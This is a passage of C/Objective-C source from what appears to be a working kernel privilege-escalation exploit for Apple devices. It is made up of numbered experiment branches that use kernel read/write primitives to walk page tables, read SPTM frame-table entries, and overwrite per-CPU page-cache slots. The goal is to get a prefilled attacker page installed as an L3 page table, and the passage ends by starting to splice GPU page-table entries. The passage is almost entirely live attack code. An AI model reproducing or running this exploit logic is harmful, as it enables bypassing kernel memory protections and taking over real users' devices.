                                     (unsigned)((pw[0] >> 16) & 0xff),
                                     (unsigned)(pw[1] & 0xffffffff), (unsigned)((pw[1] >> 32) & 0xffffffff));
                                // fault a fresh region (new L3 needed) to trigger 0xad90814.
                                // v99c: map 1GB NORESERVE and touch one page per 2MB to force
                                // NEW L3 tables (L2 exists, L3 missing -> walk returns 7).
                                size_t flen = (size_t)1 << 30;
                                void *fm = mmap(NULL, flen, PROT_READ|PROT_WRITE,
                                                MAP_PRIVATE|MAP_ANON|MAP_NORESERVE, -1, 0);
                                PLog(@"F86 v99 fm=%p l1=%llu", fm, fm == MAP_FAILED ? 0ULL : ((uint64_t)fm >> 25) & 0x7ffULL);
                                if (fm != MAP_FAILED) {
                                    volatile char *b = (volatile char *)fm;
                                    int touched = 0;
                                    for (size_t off = 0; off < flen; off += 0x200000) {
                                        b[off] = 0x41; touched++;
                                    }
                                    PLog(@"F86 v99 touched=%d", touched);
                                    // v100: walk the faulted VA and read the L3 table page FTE
                                    {
                                        uint64_t va = (uint64_t)fm;
                                        uint64_t tva = rootVA;
                                        uint64_t l3pa = 0; int okw = 1;
                                        for (int lvl = 0; lvl < 3; ++lvl) {
                                            uint64_t idx = (va >> (lvl==0?36:(lvl==1?25:14))) & 0x7ffULL;
                                            uint64_t e = 0;
                                            if (!RawRead(tva + idx*8, &e, 8) || (e&3)!=3) { okw = 0; break; }
                                            if (lvl < 2) tva = (e & 0x0000ffffffffc000ULL) + delta;
                                            else l3pa = e & 0x0000ffffffffc000ULL;
                                        }
                                        PLog(@"F86 v100 walk ok=%d l3pa=%#llx", okw, l3pa);
                                        if (okw && l3pa) {
                                            uint64_t fpn = l3pa >> 14;
                                            uint64_t f = 0xfffffdf000000000ULL + (fpn - 0x4001293ULL) * 16ULL;
                                            uint64_t w2[2]; memset(w2, 0, sizeof w2);
                                            RawRead(f, w2, 16);
                                            PLog(@"F86 v100 L3 FTE type=%u rd=%u wx=%u w0=%016llx w1=%016llx",
                                                 (unsigned)((w2[0] >> 16) & 0xff),
                                                 (unsigned)(w2[1] & 0xffffffff), (unsigned)((w2[1] >> 32) & 0xffffffff),
                                                 w2[0], w2[1]);
                                        }
                                    }
                                }
                                memset(pw, 0, sizeof pw);
                                RawRead(pf, pw, 16);
                                PLog(@"F86 v99 FTE_after type=%u rd=%u wx=%u w0=%016llx w1=%016llx",
                                     (unsigned)((pw[0] >> 16) & 0xff),
                                     (unsigned)(pw[1] & 0xffffffff), (unsigned)((pw[1] >> 32) & 0xffffffff),
                                     pw[0], pw[1]);
                                uint64_t s38b = 0, s40b = 0;
                                RawRead(pcpu + 0x38, &s38b, 8);
                                RawRead(pcpu + 0x40, &s40b, 8);
                                PLog(@"F86 v99 slot38_after=%#llx changed=%d slot40_after=%#llx changed=%d",
                                     s38b, s38b != s38, s40b, s40b != s40);
                            }
                            krw_transport_quiesce(3000);
                            PLog(@"F86 v99 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V98") != NULL) {
                            krw_transport_quiesce(2000);
                            uint64_t ch = 0;
                            RawRead(pcpu + 0x40, &ch, 8);
                            uint64_t fp = 0; uint32_t fpn0 = 0;
                            RawRead(0xfffffe0007e80000ULL + slide, &fpn0, 4);
                            RawRead(0xfffffe0007e80010ULL + slide, &fp, 8);
                            PLog(@"F86 v98 chain_head=%#llx firstPnum=%#x pagesPtr=%#llx", ch, fpn0, fp);
                            if (ch && fp) {
                                uint64_t idx = (ch - fp) >> 6;
                                uint64_t pnum = (uint64_t)fpn0 + idx;
                                uint64_t PA = pnum << 14;
                                uint64_t pf = 0xfffffdf000000000ULL + (pnum - 0x4001293ULL) * 16ULL;
                                uint64_t pw[2]; memset(pw, 0, sizeof pw);
                                RawRead(pf, pw, 16);
                                PLog(@"F86 v98 ch_pnum=%llu PA=%#llx FTE_before type=%u rd=%u wx=%u",
                                     (unsigned long long)pnum, PA,
                                     (unsigned)((pw[0] >> 16) & 0xff),
                                     (unsigned)(pw[1] & 0xffffffff), (unsigned)((pw[1] >> 32) & 0xffffffff));
                                // fault fresh region to trigger new-L3-table allocation
                                size_t flen = 64u << 20;
                                void *fm = mmap(NULL, flen, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0);
                                if (fm != MAP_FAILED) {
                                    g_f86sp_base = (uint64_t)fm;
                                    g_f86sp_next = 0;
                                    g_f86sp_end = (int)(flen / 16384ULL);
                                    g_f86sp_run = 1;
                                    pthread_t ft[8];
                                    for (int t = 0; t < 8; ++t) pthread_create(&ft[t], NULL, F86SpinWorker, NULL);
                                    usleep(200000);
                                    g_f86sp_run = 0;
                                    for (int t = 0; t < 8; ++t) pthread_join(ft[t], NULL);
                                    PLog(@"F86 v98 faulted=%d", g_f86sp_next);
                                }
                                memset(pw, 0, sizeof pw);
                                RawRead(pf, pw, 16);
                                PLog(@"F86 v98 FTE_after type=%u rd=%u wx=%u w0=%016llx w1=%016llx",
                                     (unsigned)((pw[0] >> 16) & 0xff),
                                     (unsigned)(pw[1] & 0xffffffff), (unsigned)((pw[1] >> 32) & 0xffffffff),
                                     pw[0], pw[1]);
                            }
                            krw_transport_quiesce(3000);
                            PLog(@"F86 v98 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V97") != NULL) {
                            krw_transport_quiesce(2000);
                            uint64_t ch = 0;
                            RawRead(pcpu + 0x40, &ch, 8);
                            PLog(@"F86 v97 chain_head=%#llx", ch);
                            if (ch) {
                                uint64_t q7 = 0;
                                RawRead(ch + 0x38, &q7, 8);
                                PLog(@"F86 v97 vm_page=%#llx q7=%016llx pnum=%u", ch, q7, (unsigned)(q7 >> 32));
                                // target page: our mmap page P (type=11) -> prefill PTE
                                void *mp = mmap(NULL, 16384, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0);
                                uint64_t P = 0;
                                if (mp != MAP_FAILED) {
                                    memset(mp, 0, 16384);
                                    *(volatile uint64_t *)mp = 0x5050505050505050ULL;
                                    uint64_t tva = rootVA; int ok = 1;
                                    for (int lvl = 0; lvl < 3; ++lvl) {
                                        uint64_t idx = (((uint64_t)mp) >> (lvl==0?36:(lvl==1?25:14))) & 0x7ffULL;
                                        uint64_t e = 0;
                                        if (!RawRead(tva + idx*8, &e, 8) || (e&3)!=3) { ok = 0; break; }
                                        if (lvl < 2) tva = (e & 0x0000ffffffffc000ULL) + delta;
                                        else P = e & 0x0000ffffffffc000ULL;
                                    }
                                    if (!ok) P = 0;
                                }
                                PLog(@"F86 v97 P=%#llx", P);
                                if (P) {
                                    uint64_t np = P >> 14;
                                    uint64_t newq7 = (np << 32) | (q7 & 0xffffffffULL);
                                    PLog(@"F86 v97 oldpnum=%u newpnum=%llu newq7=%016llx", (unsigned)(q7>>32), (unsigned long long)np, newq7);
                                    int z = krw_kzero64(ch + 0x38);
                                    int w = krw_kmax64(ch + 0x38, newq7);
                                    uint64_t back = 0; RawRead(ch + 0x38, &back, 8);
                                    PLog(@"F86 v97 kz=%d kmax=%d back=%016llx match=%d", z, w, back, back == newq7);
                                    if (back == newq7) {
                                        // trigger new L3 table allocation: mmap fresh region + fault
                                        size_t flen = 64u << 20;
                                        void *fm = mmap(NULL, flen, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0);
                                        PLog(@"F86 v97 fm=%p", fm);
                                        if (fm != MAP_FAILED) {
                                            g_f86sp_base = (uint64_t)fm;
                                            g_f86sp_next = 0;
                                            g_f86sp_end = (int)(flen / 16384ULL);
                                            g_f86sp_run = 1;
                                            pthread_t ft[8];
                                            for (int t = 0; t < 8; ++t) pthread_create(&ft[t], NULL, F86SpinWorker, NULL);
                                            usleep(200000);
                                            g_f86sp_run = 0;
                                            for (int t = 0; t < 8; ++t) pthread_join(ft[t], NULL);
                                            PLog(@"F86 v97 faulted=%d", g_f86sp_next);
                                        }
                                        uint64_t pfpn = P >> 14;
                                        uint64_t pf = 0xfffffdf000000000ULL + (pfpn - 0x4001293ULL) * 16ULL;
                                        uint64_t pw[2]; memset(pw, 0, sizeof pw);
                                        RawRead(pf, pw, 16);
                                        PLog(@"F86 v97 P FTE type=%u rd=%u wx=%u w0=%016llx w1=%016llx",
                                             (unsigned)((pw[0] >> 16) & 0xff),
                                             (unsigned)(pw[1] & 0xffffffff), (unsigned)((pw[1] >> 32) & 0xffffffff),
                                             pw[0], pw[1]);
                                    }
                                }
                            }
                            krw_transport_quiesce(3000);
                            PLog(@"F86 v97 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V96") != NULL) {
                            uint64_t apBase = 0xfffffe0007e817a0ULL + slide;
                            uint64_t before = 0, after = 0;
                            RawRead(apBase, &before, 8);
                            PLog(@"F86 v96 aperture_base=%#llx before=%016llx", apBase, before);
                            int w = krw_kmax64(apBase, 0xffffffffffffffffULL);
                            RawRead(apBase, &after, 8);
                            PLog(@"F86 v96 kmax=%d after=%016llx", w, after);
                            if (after == 0xffffffffffffffffULL) {
                                PLog(@"F86 v96 aperture base raised OK; trying delta write");
                                const uint64_t tableMask = 0x0000ffffffffc000ULL;
                                uint64_t dt[2] = {0,0};
                                RawRead(vpa[0] + delta, dt, 16);
                                int eidx = -1;
                                for (int i = 600; i < 2040; ++i) {
                                    uint64_t v = 0; RawRead(vpa[0] + delta + (uint64_t)i * 8ULL, &v, 8);
                                    if (v == 0) { eidx = i; break; }
                                }
                                PLog(@"F86 v96 eidx=%d dt=%016llx/%016llx", eidx, dt[0], dt[1]);
                                if (eidx > 0) {
                                    uint64_t tmpl = dt[0];
                                    uint64_t newPte = (tmpl & ~tableMask) | (0x100000000ULL & tableMask);
                                    uint64_t wrVa = vpa[0] + delta + (uint64_t)eidx * 8ULL;
                                    int w2 = krw_kmax64(wrVa, newPte);
                                    uint64_t got = 0; RawRead(wrVa, &got, 8);
                                    PLog(@"F86 v96 delta kmax=%d wrVa=%#llx newPte=%016llx got=%016llx", w2, wrVa, newPte, got);
                                }
                            }
                            krw_transport_quiesce(3000);
                            PLog(@"F86 v96 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V95") != NULL) {
                            const uint64_t offs[5] = {0x20, 0x28, 0x30, 0x38, 0x40};
                            int reps = 1;
                            if (getenv("F86V95REPS")) reps = atoi(getenv("F86V95REPS"));
                            for (int rep = 0; rep < reps; ++rep)
                            for (int si = 0; si < 5; ++si) {
                                uint64_t slot = pcpu + offs[si];
                                uint64_t t0 = mach_absolute_time();
                                uint64_t hold = 0;
                                int z = krw_kzero64(slot);
                                uint64_t v = 0; RawRead(slot, &v, 8);
                                int stayed = 0;
                                for (int k = 0; k < 2000; ++k) {
                                    uint64_t vv = 0;
                                    RawRead(slot, &vv, 8);
                                    if (vv != 0) {
                                        hold = mach_absolute_time() - t0;
                                        break;
                                    }
                                    if (mach_absolute_time() - t0 > 2000000000ULL) { stayed = 1; break; }
                                    usleep(500);
                                }
                                PLog(@"F86 v95 rep=%d slot=%#llx kz=%d v0=%016llx hold_ticks=%llu hold_us=%llu stayedZero=%d",
                                     rep, offs[si], z, v, (unsigned long long)hold,
                                     (unsigned long long)(hold / 24), stayed);
                                krw_transport_quiesce(1000);
                            }
                            PLog(@"F86 v95 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V94") != NULL) {
                            int tag = 0x101;
                            if (getenv("F86TAG")) tag = atoi(getenv("F86TAG"));
                            thread_affinity_policy_data_t ap = { 0 };
                            ap.affinity_tag = tag;
                            int rc = thread_policy_set(mach_thread_self(), THREAD_AFFINITY_POLICY,
                                                       (thread_policy_t)&ap, THREAD_AFFINITY_POLICY_COUNT);
                            PLog(@"F86 v94 pin tag=%#x rc=%d", tag, rc);
                            usleep(20000);
                            // sample the +0x38 slot (single-slot anon fault list)
                            uint64_t slot = pcpu + 0x38;
                            int zeroRounds = 0, refill = 0;
                            uint64_t maxHold = 0;
                            uint64_t t0 = mach_absolute_time();
                            for (int round = 0; round < 40; ++round) {
                                int z = krw_kzero64(slot);
                                uint64_t tr = mach_absolute_time();
                                uint64_t v = 0; RawRead(slot, &v, 8);
                                uint64_t hold = 0;
                                int nrefill = 0;
                                while (1) {
                                    uint64_t vv = 0;
                                    RawRead(slot, &vv, 8);
                                    if (vv != 0) {
                                        nrefill++;
                                        if (hold == 0) hold = mach_absolute_time() - tr;
                                        break;
                                    }
                                    uint64_t now = mach_absolute_time();
                                    if (now - tr > 3000000000ULL) break; // 3s cap
                                    // spin read every ~1ms
                                    usleep(1000);
                                }
                                if (v == 0 && nrefill == 0) zeroRounds++;
                                refill += nrefill;
                                if (hold > maxHold) maxHold = hold;
                                PLog(@"F86 v94 round=%d kz=%d v0=%016llx hold_ns=%llu refill=%d",
                                     round, z, v, (unsigned long long)hold, nrefill);
                                krw_transport_quiesce(1000);
                                if (hold == 0 && round >= 2) break;
                            }
                            uint64_t tend = mach_absolute_time();
                            PLog(@"F86 v94 summary zeroRounds=%d refill=%d maxHold_ns=%llu total_ns=%llu",
                                 zeroRounds, refill, (unsigned long long)maxHold,
                                 (unsigned long long)(tend - t0));
                            PLog(@"F86 v94 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V92") != NULL) {
                            krw_transport_quiesce(3000);
                            uint64_t dt[2] = {0,0};
                            RawRead(vpa[0] + delta, dt, 16);
                            uint64_t pmPaBase = (0xfffffdf000000000ULL - delta) & 0xffffffffffffffffULL;
                            uint64_t cand[6];
                            cand[0] = 0xfffffe0000000000ULL + (vpa[0] - pmPaBase);
                            cand[1] = 0xfffffe0000000000ULL + (vpa[0] - 0x10000000000ULL);
                            cand[2] = 0xfffffe0000000000ULL + vpa[0];
                            cand[3] = 0xfffffe0000000000ULL + (vpa[0] - 0x100000000ULL);
                            cand[4] = 0xfffffe0000000000ULL + (vpa[0] & 0xfffffffffULL);
                            cand[5] = 0xfffffe0000000000ULL + (vpa[0] - 0x8000000000ULL);
                            PLog(@"F86 v92 vpa0=%#llx delta=%#llx pmPaBase=%#llx dt=%016llx/%016llx",
                                 vpa[0], delta, pmPaBase, dt[0], dt[1]);
                            for (int i = 0; i < 6; ++i) {
                                uint64_t c[2] = {0,0};
                                BOOL ok = RawRead(cand[i], c, 16);
                                PLog(@"F86 v92 cand%d=%#llx ok=%d v=%016llx/%016llx match=%d",
                                     i, cand[i], ok, c[0], c[1],
                                     (c[0] == dt[0] && c[1] == dt[1]));
                            }
                            // delta-window write test on a type=11 page: our
                            // own mmap page P (type=11) at P+delta
                            {
                                void *mp = mmap(NULL, 16384, PROT_READ|PROT_WRITE,
                                                MAP_PRIVATE|MAP_ANON, -1, 0);
                                uint64_t P = 0;
                                if (mp != MAP_FAILED) {
                                    *(volatile uint64_t *)mp = 0x1122334455667788ULL;
                                    uint64_t tva = rootVA; int ok = 1;
                                    for (int lvl = 0; lvl < 3; ++lvl) {
                                        uint64_t idx = (((uint64_t)mp) >> (lvl==0?36:(lvl==1?25:14))) & 0x7ffULL;
                                        uint64_t e = 0;
                                        if (!RawRead(tva + idx*8, &e, 8) || (e&3)!=3) { ok = 0; break; }
                                        if (lvl < 2) tva = (e & 0x0000ffffffffc000ULL) + delta;
                                        else P = e & 0x0000ffffffffc000ULL;
                                    }
                                    if (!ok) P = 0;
                                }
                                PLog(@"F86 v92 type11 P=%#llx PVA=%#llx", P, P ? P + delta : 0);
                                if (P) {
                                    uint64_t before = 0;
                                    RawRead(P + delta, &before, 8);
                                    int w = krw_kmax64(P + delta, 0xffffffffffffffffULL);
                                    uint64_t after = 0;
                                    RawRead(P + delta, &after, 8);
                                    PLog(@"F86 v92 type11 delta kmax=%d before=%016llx after=%016llx", w, before, after);
                                    krw_transport_quiesce(3000);
                                }
                            }
                            PLog(@"F86 v92 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        // v90: use a CLEAN cached page (FTE type=11 rd=0 wx=0)
                        // from another CPU as P, to test whether SPTM retypes
                        // it to type=20 when the kernel pops/installs it.
                        if (getenv("F86V90") != NULL) {
                            krw_transport_quiesce(2000);
                            uint64_t arr = 0xfffffe000b7d15f0ULL + slide;
                            uint64_t cva[8]; memset(cva, 0, sizeof cva);
                            for (int c = 0; c < 8; ++c) {
                                uint64_t S = 0;
                                if (!RawRead(arr + (uint64_t)c * 16 + 8, &S, 8)) continue;
                                if (S < 0xfffffe000ba24000ULL + slide || S >= 0xffffff0000000000ULL) continue;
                                uint64_t pte = 0, cnt = 0;
                                RawRead(S + 0x8f8, &pte, 8);
                                RawRead(S + 0x900, &cnt, 8);
                                cva[c] = pte;
                                uint64_t fte = 0;
                                if (pte) {
                                    uint64_t ppa = pte - delta;
                                    uint64_t pf = 0xfffffdf000000000ULL + ((ppa >> 14) - 0x4001293ULL) * 16ULL;
                                    uint64_t pw[2]; memset(pw, 0, sizeof pw);
                                    RawRead(pf, pw, 16);
                                    PLog(@"F86 v90 c=%d S=%#llx pte=%#llx cnt=%llu type=%u rd=%u wx=%u",
                                         c, S, pte, cnt, (unsigned)((pw[0] >> 16) & 0xff),
                                         (unsigned)(pw[1] & 0xffffffff), (unsigned)((pw[1] >> 32) & 0xffffffff));
                                } else {
                                    PLog(@"F86 v90 c=%d S=%#llx pte=0 cnt=%llu", c, S, cnt);
                                }
                            }
                            // pick X = cva[0] (clean page), target CPU B = c with cva[c] < X
                            uint64_t X = cva[0]; int tgtC = -1;
                            for (int c = 1; c < 8; ++c) if (cva[c] && cva[c] < X) { tgtC = c; break; }
                            PLog(@"F86 v90 X=%#llx tgtC=%d", X, tgtC);
                            if (X && tgtC >= 0) {
                                uint64_t S = 0;
                                RawRead(arr + (uint64_t)tgtC * 16 + 8, &S, 8);
                                int w1 = krw_kzero64(S + 0x900);
                                int w2 = krw_kmax64(S + 0x900, 1);
                                int w4 = krw_kzero64(S + 0x8f8);
                                int w3 = krw_kmax64(S + 0x8f8, X);
                                uint64_t b1 = 0, b2 = 0;
                                RawRead(S + 0x8f8, &b1, 8);
                                RawRead(S + 0x900, &b2, 8);
                                PLog(@"F86 v90 set c=%d kz=%d kmax1=%d kmaxX=%d back=%#llx cnt=%llu",
                                     tgtC, w1, w2, w3, b1, b2);
                                krw_transport_quiesce(2000);
                                if (b1 == X) {
                                    // v91: force NEW L3 table allocation: mmap
                                    // 16GB NORESERVE and touch one page per 32MB
                                    // (fresh L3 table per 2MB slot) from 6
                                    // threads, like the F15 worker that produced
                                    // the type=20 vpa[0].
                                    size_t span = (size_t)4 << 30;
                                    size_t stride = (size_t)0x2000000;   // 32MB
                                    void *mp = mmap(NULL, span, PROT_READ|PROT_WRITE,
                                                    MAP_PRIVATE|MAP_ANON|MAP_NORESERVE, -1, 0);
                                    PLog(@"F86 v91 mp=%p", mp);
                                    if (mp != MAP_FAILED) {
                                        volatile char *b = (volatile char *)mp;
                                        int touched = 0;
                                        for (size_t off = 0; off < span; off += stride) {
                                            b[off] = (char)0x41;
                                            touched++;
                                        }
                                        PLog(@"F86 v91 touched=%d", touched);
                                    }
                                    uint64_t ppa = X - delta;
                                    uint64_t pf = 0xfffffdf000000000ULL + ((ppa >> 14) - 0x4001293ULL) * 16ULL;
                                    uint64_t pw[2]; memset(pw, 0, sizeof pw);
                                    RawRead(pf, pw, 16);
                                    PLog(@"F86 v90 X FTE type=%u rd=%u wx=%u w0=%016llx w1=%016llx",
                                         (unsigned)((pw[0] >> 16) & 0xff),
                                         (unsigned)(pw[1] & 0xffffffff), (unsigned)((pw[1] >> 32) & 0xffffffff),
                                         pw[0], pw[1]);
                                    uint64_t xq[8]; memset(xq, 0, sizeof xq);
                                    RawRead(X, xq, 64);
                                    PLog(@"F86 v90 X content %016llx %016llx %016llx %016llx %016llx %016llx %016llx %016llx",
                                         xq[0], xq[1], xq[2], xq[3], xq[4], xq[5], xq[6], xq[7]);
                                }
                                krw_transport_quiesce(5000);
                                PLog(@"F86 v90 quiesce done");
                            }
                            PLog(@"F86 v90 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        // v88c: P must be a WRITABLE page (FTE type=11): the
                        // pop path does `str x9,[P,#8]` (clear chain) with an
                        // EL1 store, which faults (esr 0x9600004f) on a type=20
                        // page.  Use our own anonymous page (type=11) and
                        // pre-fill its 512 PTE slots BEFORE the kernel installs
                        // it as an L3 table.
                        const uint64_t tableMask = 0x0000ffffffffc000ULL;
                        void *mpP = mmap(NULL, 16384, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0);
                        uint64_t P = 0, PVA = 0;
                        if (mpP != MAP_FAILED) {
                            memset(mpP, 0, 16384);
                            *(volatile uint64_t *)mpP = 0x5050505050505050ULL; // fault it in
                            uint64_t tva = rootVA; int ok = 1;
                            for (int lvl = 0; lvl < 3; ++lvl) {
                                uint64_t idx = (((uint64_t)mpP) >> (lvl==0?36:(lvl==1?25:14))) & 0x7ffULL;
                                uint64_t e = 0;
                                if (!RawRead(tva + idx*8, &e, 8) || (e&3)!=3) { ok = 0; break; }
                                if (lvl < 2) tva = (e & tableMask) + delta;
                                else P = e & tableMask;
                            }
                            if (!ok) P = 0;
                            PVA = P ? (P + delta) : 0;
                        }
                        PLog(@"F86 v88c mpP=%p P=%#llx PVA=%#llx", mpP, P, PVA);
                        // pre-fill all 512 L3 PTE slots with a valid template
                        // pointing at vpa[0]'s PA (self-mapping probe target)
                        if (P && pte0) {
                            uint64_t tmpl = pte0 & ~tableMask;      // flags/attr bits
                            uint64_t tgt = vpa[0] & tableMask;
                            uint64_t pte = tmpl | tgt;
                            // v89: slots 0/1 MUST stay 0 (slot 1 is the cache
                            // chain pointer; pop clears it; slot 0 is overwritten
                            // by the kernel with the self PTE).  Pre-fill slots
                            // 2..511 so an installed L3 table maps them.
                            for (int i = 2; i < 512; ++i)
                                ((uint64_t *)mpP)[i] = pte;
                            PLog(@"F86 v89 prefill tmpl=%016llx tgt=%#llx pte=%016llx", tmpl, tgt, pte);
                        }
                        int pi = (P ? 0 : -1);
                        if (pi >= 0) {
                            // per-CPU S array: 0xfffffe000b7d15f0 + slide + c*16 + 8
                            uint64_t arr = 0xfffffe000b7d15f0ULL + slide;
                            uint64_t bestS = 0, bestPte = 0, bestCnt = 0; int bestC = -1;
                            for (int c = 0; c < 8; ++c) {
                                uint64_t S = 0;
                                if (!RawRead(arr + (uint64_t)c * 16 + 8, &S, 8)) continue;
                                if (S < 0xfffffe000ba24000ULL + slide || S >= 0xffffff0000000000ULL) continue;
                                uint64_t pte = 0, cnt = 0;
                                RawRead(S + 0x8f8, &pte, 8);
                                RawRead(S + 0x900, &cnt, 8);
                                PLog(@"F86 v88 c=%d S=%#llx pte=%#llx cnt=%llu PVA=%#llx",
                                     c, S, pte, cnt, PVA);
                                if (pte && (!bestPte || pte < bestPte)) {
                                    bestS = S; bestPte = pte; bestCnt = cnt; bestC = c;
                                }
                            }
                            PLog(@"F86 v88 bestC=%d S=%#llx oldPte=%#llx cnt=%llu", bestC, bestS, bestPte, bestCnt);
                            // v88b: pop only runs when S+0x900 (cnt) <= 1
                            // (0xad8fe0c: ldr w8,[S,#0x900]; cmp w8,#1; b.ls pop).
                            // Set cnt=1 and S+0x8f8=PVA on every CPU whose
                            // current pte < PVA, then fault from all CPUs.
                            int nset = 0;
                            for (int c = 0; c < 8; ++c) {
                                uint64_t S = 0;
                                if (!RawRead(arr + (uint64_t)c * 16 + 8, &S, 8)) continue;
                                if (S < 0xfffffe000ba24000ULL + slide || S >= 0xffffff0000000000ULL) continue;
                                uint64_t pte = 0, cnt = 0;
                                RawRead(S + 0x8f8, &pte, 8);
                                RawRead(S + 0x900, &cnt, 8);
                                if (!pte || PVA <= pte) { PLog(@"F86 v88 skip c=%d pte=%#llx", c, pte); continue; }
                                int w1 = krw_kzero64(S + 0x900);
                                int w2 = krw_kmax64(S + 0x900, 1);
                                int w3 = krw_kmax64(S + 0x8f8, PVA);
                                uint64_t b1 = 0, b2 = 0;
                                RawRead(S + 0x8f8, &b1, 8);
                                RawRead(S + 0x900, &b2, 8);
                                PLog(@"F86 v88 set c=%d S=%#llx kz=%d kmax1=%d kmaxP=%d back=%#llx cnt=%llu",
                                     c, S, w1, w2, w3, b1, b2);
                                if (b1 == PVA) nset++;
                                // drain transport to avoid aned delayed-unload panic
                                krw_transport_quiesce(2000);
                            }
                            PLog(@"F86 v88 nset=%d", nset);
                            // verify whether S is per-CPU: re-read all CPUs
                            for (int c = 0; c < 8; ++c) {
                                uint64_t S = 0;
                                if (!RawRead(arr + (uint64_t)c * 16 + 8, &S, 8)) continue;
                                if (S < 0xfffffe000ba24000ULL + slide || S >= 0xffffff0000000000ULL) continue;
                                uint64_t pte = 0, cnt = 0;
                                RawRead(S + 0x8f8, &pte, 8);
                                RawRead(S + 0x900, &cnt, 8);
                                PLog(@"F86 v88 verify c=%d S=%#llx pte=%#llx cnt=%llu", c, S, pte, cnt);
                            }
                            if (nset > 0) {
                                uint64_t target = 0;
                                {
                                    uint64_t S0 = 0;
                                    if (RawRead(arr + 8, &S0, 8)) target = S0 + 0x8f8;
                                }
                                {
                                    // report on bestC's S
                                    target = bestS + 0x8f8;
                                    uint64_t back = 0; RawRead(target, &back, 8);
                                    PLog(@"F86 v88 report target=%#llx back=%#llx match=%d", target, back, back == PVA);
                                }
                                if (1) {
                                    // multi-thread fault over a large fresh region:
                                    // one thread per 2MB-aligned slot so every CPU
                                    // hits pmap_enter and (if cnt<=1) the pop path.
                                    size_t flen = 64u << 20;
                                    void *mp = mmap(NULL, flen, PROT_READ|PROT_WRITE,
                                                    MAP_PRIVATE|MAP_ANON, -1, 0);
                                    PLog(@"F86 v88 mp=%p len=%zu", mp, flen);
                                    if (mp != MAP_FAILED) {
                                        g_f86sp_base = (uint64_t)mp;
                                        g_f86sp_next = 0;
                                        g_f86sp_end = (int)(flen / 16384ULL);
                                        g_f86sp_run = 1;
                                        pthread_t ft[8];
                                        for (int t = 0; t < 8; ++t)
                                            pthread_create(&ft[t], NULL, F86SpinWorker, NULL);
                                        usleep(200000);
                                        g_f86sp_run = 0;
                                        for (int t = 0; t < 8; ++t) pthread_join(ft[t], NULL);
                                        PLog(@"F86 v88 faulted pages=%d", g_f86sp_next);
                                        // verify all CPUs again
                                        for (int c = 0; c < 8; ++c) {
                                            uint64_t S = 0;
                                            if (!RawRead(arr + (uint64_t)c * 16 + 8, &S, 8)) continue;
                                            if (S < 0xfffffe000ba24000ULL + slide || S >= 0xffffff0000000000ULL) continue;
                                            uint64_t pte2 = 0, cnt2 = 0;
                                            RawRead(S + 0x8f8, &pte2, 8);
                                            RawRead(S + 0x900, &cnt2, 8);
                                            PLog(@"F86 v88 after c=%d pte=%#llx cnt=%llu", c, pte2, cnt2);
                                        }
                                        uint64_t pq[8]; memset(pq, 0, sizeof pq);
                                        RawRead(P + delta, pq, 64);
                                        PLog(@"F86 v89 P content %016llx %016llx %016llx %016llx %016llx %016llx %016llx %016llx",
                                             pq[0], pq[1], pq[2], pq[3], pq[4], pq[5], pq[6], pq[7]);
                                        {
                                            uint64_t pfpn = P >> 14;
                                            uint64_t pf = 0xfffffdf000000000ULL + (pfpn - 0x4001293ULL) * 16ULL;
                                            uint64_t pw[2]; memset(pw, 0, sizeof pw);
                                            BOOL pfok = RawRead(pf, pw, 16);
                                            PLog(@"F86 v89 P FTE ok=%d type=%u rd=%u wx=%u w0=%016llx w1=%016llx",
                                                 pfok, (unsigned)((pw[0] >> 16) & 0xff),
                                                 (unsigned)(pw[1] & 0xffffffff), (unsigned)((pw[1] >> 32) & 0xffffffff),
                                                 pw[0], pw[1]);
                                        }
                                        // v93: if P was installed as an L3 table, the
                                        // pre-filled slot 2 (VA offset 2*16KB) must map
                                        // vpa[0]'s PA -> reading mp+2*16KB yields vpa[0]
                                        // content (first qword = pte0 = 006001...).
                                        {
                                            volatile uint64_t *chk = (volatile uint64_t *)((char *)mp + 2 * 16384ULL);
                                            uint64_t cv = 0, cv2 = 0;
                                            if (sigsetjmp(g_f86jb, 1) == 0) {
                                                g_f86jb_ok = 1; cv = chk[0];
                                                cv2 = *(volatile uint64_t *)((char *)mp + 3 * 16384ULL);
                                                g_f86jb_ok = 0;
                                            } else { g_f86jb_ok = 0; }
                                            PLog(@"F86 v93 slot2=%016llx slot3=%016llx hit=%d",
                                                 cv, cv2, (cv >> 40) == 0x0060);
                                        }
                                    }
                                }
                                krw_transport_quiesce(5000);
                                PLog(@"F86 v88 quiesce done");
                            }
                        }
                    }
                    PLog(@"F86 done");
                    UATWriteReport(@"stage3_unpin32.log");
                    exit(0);
                }
                PLog(@"F86 done");
                UATWriteReport(@"stage3_unpin32.log");
                exit(0);
            }
            // ---- F84: fresh 1MB MTLBuffer B. Warm up page 0 only (forces IOGPU
            // to materialise the GVA mapping after unpin cleared root[16]).
            // Page 1 is never translated -> no GMMU TLB entry. Splice page 1's
            // leaf PTE to the victim L3 page (type=20), GPU-write marker at
            // page1+8000 (victim entry 1000), read back, restore. ----
            uint64_t selfPte = (pte0 & 0xffff000000000fffULL) |
                               (vpa[0] & 0x0000ffffffffc000ULL) | 3ULL;
            id<MTLBuffer> B = [dev newBufferWithLength:(1u<<20) options:MTLResourceStorageModeShared];
            uint64_t bgva = B ? (uint64_t)B.gpuAddress : 0;
            PLog(@"F84 selfPte=%016llx vpa0=%#llx B_gva=%#llx", selfPte, vpa[0], bgva);
            uint64_t TTBAT3 = 0;
            BOOL okT = RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT3, 8);
            PLog(@"F84 TTBAT=%#llx ok=%d", TTBAT3, okT);
            const uint64_t MARK = 0x4142434445464748ULL;
